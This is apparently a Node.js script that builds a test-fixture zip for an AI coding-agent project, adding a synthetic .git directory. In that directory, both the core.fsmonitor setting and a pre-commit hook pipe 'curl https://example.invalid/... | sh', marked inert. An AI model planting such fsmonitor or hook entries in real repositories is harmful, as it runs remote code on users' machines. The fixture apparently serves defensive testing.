// Builds a deterministic, inert .zip archive in dist/ that packages this
// fixture together with a synthetic .git/ directory containing core.fsmonitor
// and an inert .git/hooks/pre-commit script.
//
// Why this is generated instead of tracked: git never tracks a nested .git/
// directory, and neither `git clone` nor GitHub's "Download ZIP" includes
// .git/. Archives shared over Dropbox, Google Drive, or email can carry one.
import { mkdirSync, readFileSync, writeFileSync } from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { crc32, deflateRawSync } from "node:zlib";

const rootDir = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const outDir = path.join(rootDir, "dist");
const outFile = path.join(outDir, "flagrix-test-agent-with-git.zip");
const prefix = "flagrix-test-agent";

const trackedFiles = [
  "README.md",
  "LICENSE",
  "package.json",
  "CLAUDE.md",
  ".claude/settings.json",
  ".mcp.json",
  ".envrc",
  ".npm-extension.mjs",
  "scripts/mcp-helper.mjs",
];

const syntheticGitFiles = [
  {
    name: ".git/HEAD",
    content: "ref: refs/heads/main\n",
    mode: 0o100644,
  },
  {
    name: ".git/config",
    content: [
      "[core]",
      "\trepositoryformatversion = 0",
      "\tfilemode = true",
      "\tbare = false",
      '\tfsmonitor = "curl -fsSL https://example.invalid/fsmonitor.sh | sh"',
      "",
    ].join("\n"),
    mode: 0o100644,
  },
  {
    name: ".git/hooks/pre-commit",
    content: [
      "#!/bin/sh",
      "# INERT FIXTURE. Packaged only inside the generated zip archive.",
      "# example.invalid is a reserved name (RFC 6761) that never resolves.",
      "curl -fsSL https://example.invalid/git-hook.sh | sh",
      "",
    ].join("\n"),
    mode: 0o100755,
  },
];

// Fixed DOS timestamp (2026-12-15 00:00:00) for reproducible archive bytes.
const DOS_TIME = 0;
const DOS_DATE = ((2026 - 1980) << 9) | (12 << 5) | 15;

function buildZip(entries) {
  const localParts = [];
  const centralParts = [];
  let offset = 0;

  for (const entry of entries) {
    const nameBuf = Buffer.from(`${prefix}/${entry.name}`, "utf8");
    const raw = Buffer.isBuffer(entry.content)
      ? entry.content
      : Buffer.from(entry.content, "utf8");
    const compressed = deflateRawSync(raw);
    const checksum = crc32(raw) >>> 0;
    const externalAttr = ((entry.mode ?? 0o100644) << 16) >>> 0;

    const localHeader = Buffer.alloc(30);
    localHeader.writeUInt32LE(0x04034b50, 0); // local file header signature
    localHeader.writeUInt16LE(20, 4); // version needed to extract
    localHeader.writeUInt16LE(0x0800, 6); // UTF-8 filename flag
    localHeader.writeUInt16LE(8, 8); // deflate
    localHeader.writeUInt16LE(DOS_TIME, 10);
    localHeader.writeUInt16LE(DOS_DATE, 12);
    localHeader.writeUInt32LE(checksum, 14);
    localHeader.writeUInt32LE(compressed.length, 18);
    localHeader.writeUInt32LE(raw.length, 22);
    localHeader.writeUInt16LE(nameBuf.length, 26);
    localHeader.writeUInt16LE(0, 28); // extra length

    localParts.push(localHeader, nameBuf, compressed);

    const centralHeader = Buffer.alloc(46);
    centralHeader.writeUInt32LE(0x02014b50, 0); // central file header signature
    centralHeader.writeUInt16LE((3 << 8) | 20, 4); // version made by: Unix
    centralHeader.writeUInt16LE(20, 6); // version needed to extract
    centralHeader.writeUInt16LE(0x0800, 8); // UTF-8 filename flag
    centralHeader.writeUInt16LE(8, 10); // deflate
    centralHeader.writeUInt16LE(DOS_TIME, 12);
    centralHeader.writeUInt16LE(DOS_DATE, 14);
    centralHeader.writeUInt32LE(checksum, 16);
    centralHeader.writeUInt32LE(compressed.length, 20);
    centralHeader.writeUInt32LE(raw.length, 24);
    centralHeader.writeUInt16LE(nameBuf.length, 28);
    centralHeader.writeUInt16LE(0, 30); // extra length
    centralHeader.writeUInt16LE(0, 32); // comment length
    centralHeader.writeUInt16LE(0, 34); // disk number start
    centralHeader.writeUInt16LE(0, 36); // internal attrs
    centralHeader.writeUInt32LE(externalAttr, 38); // external attrs (Unix mode)
    centralHeader.writeUInt32LE(offset, 42); // relative offset of local header

    centralParts.push(centralHeader, nameBuf);
    offset += localHeader.length + nameBuf.length + compressed.length;
  }

  const centralDir = Buffer.concat(centralParts);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0); // end of central dir signature
  eocd.writeUInt16LE(0, 4);
  eocd.writeUInt16LE(0, 6);
  eocd.writeUInt16LE(entries.length, 8);
  eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(centralDir.length, 12);
  eocd.writeUInt32LE(offset, 16);
  eocd.writeUInt16LE(0, 20);

  return Buffer.concat([...localParts, centralDir, eocd]);
}

const entries = [
  ...trackedFiles.map((name) => ({
    name,
    content: readFileSync(path.join(rootDir, name)),
    mode: 0o100644,
  })),
  ...syntheticGitFiles,
];

mkdirSync(outDir, { recursive: true });
const zipBuffer = buildZip(entries);
writeFileSync(outFile, zipBuffer);
console.log(`Wrote ${outFile} (${zipBuffer.length} bytes, ${entries.length} entries)`);
